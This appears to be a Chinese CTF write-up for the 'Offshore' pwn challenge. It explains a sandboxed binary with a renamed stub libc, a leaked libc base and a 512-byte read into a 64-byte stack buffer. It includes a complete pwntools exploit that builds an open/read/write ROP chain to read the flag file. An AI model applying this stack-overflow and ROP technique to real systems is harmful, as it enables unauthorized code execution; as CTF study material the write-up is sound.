---
title: "Offshore｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week1，Offshore 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week1"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 5
challenge: "Offshore"
discipline: "Pwn"
week: "Week1"
ShowToc: true
ShowPostNavLinks: true
---

~~学长巧改libc库，学弟误入断头台~~

依旧查保：

![Offshore 解题截图 1](4a6e52c86a24dcaf31623db517547ae3.png)

RUNPATH是个什么，先看看IDA分析出来什么东西吧：

![Offshore 解题截图 2](939ba9a76bd9c379c157581d5f9a368b.png)

~~伪代码很吊，学弟瞅了会哭泣。~~

其实这题的libc库被改了，因为14KB太小了，逆完这玩意啥都有了

![Offshore 解题截图 3](5da6c26c0c2aef6f59d57062d2341493.png)

| `vulkan_ring_push` | `read`(系统调用 0) |
| --- | --- |
| `__gnu_lto_hash` | `write`(系统调用 1) |
| `ns_resolve_ptr` | `open`(系统调用 2) |
| `io_uring_cq_advance` | `close`(系统调用 3) |
| `__libc_text_width` | `strlen` |
| `__libc_collate_cmp` | `strcmp` |
| `__libc_grapheme_find` | `strchr` |
| `pthread_cancel_unwind` | **装沙箱的函数** |

翻译一下，剩下的要么啥也不干作用只有增加解题人分析成本，要么是gadget，沙箱禁了execve，只能ORW了。但落到实处我们还是需要泄露libc基址，但是有个有趣的：

![Offshore 解题截图 4](30bc114dcf95b6223ce0470018a6b944.png)

欸你怎么把libc基址给我了。但光有libc基址没漏洞也没用，漏洞在我们选4的时候：

![Offshore 解题截图 5](250b9fc4d4e8dcd373a73b891e013279.png)

这个函数的参数是512，也就是读512字节，而缓冲区注意到sub rsp, 0x40的存在，也就64字节，这里就溢出控制rip了，下面写exp。但是因为题里给的flag位置由于PIE基址不好泄露的原因我就写到bss了。

exp:

```python
from pwn import *
context(arch = 'amd64' , os = 'Linux')
io = remote('nc1.ctfplus.cn', 44404)
libc = ELF('./libc.so.6')

io.sendlineafter(b'berth > ', b'3')
io.recvuntil(b'  0x')
libc_base = int(io.recvuntil(b'-', drop = True), 16)

pop_rdi = libc_base + libc.sym['crypto_aes_round']
pop_rsi = libc_base + libc.sym['crypto_chacha_block']
pop_rdx = libc_base + libc.sym['crypto_poly1305_update']
read_stub = libc_base + libc.sym['vulkan_ring_push']
open_stub = libc_base + libc.sym['ns_resolve_ptr']
write_stub = libc_base + libc.sym['__gnu_lto_hash']
bss = libc_base + libc.sym['jemalloc_arena_ctl']

# 菜单4 第二次 manifest 行读 0x200 字节进 0x40 栈帧;buffer 到返回地址 0x58
# 桩 libc 的 bss 可写,拿来放路径和读出的 flag,避开 PIE 路径地址,这里是因为PIE基址不好泄露
rop = flat(
    pop_rdi, 0,
    pop_rsi, bss, 0,
    pop_rdx, 0x20,
    read_stub,
    pop_rdi, bss,
    pop_rsi, 0, 0,
    pop_rdx, 0,
    open_stub,
    pop_rdi, 3,
    pop_rsi, bss + 0x100, 0,
    pop_rdx, 0x100,
    read_stub,
    pop_rdi, 1,
    pop_rsi, bss + 0x100, 0,
    pop_rdx, 0x100,
    write_stub,
)
payload = b'A' * 0x58 + rop
payload = payload.ljust(0x200, b'B')

io.sendlineafter(b'berth > ', b'4')
io.sendlineafter(b' : ', b'1')

io.sendafter(b'header line : ', b'header'.ljust(0x38, b'A'))
io.sendafter(b'cargo line : ', payload)

io.send(b'/home/ctf/flag\x00')
io.interactive()
```

总感觉自己写麻烦了，但写出来后我没继续往下寻思
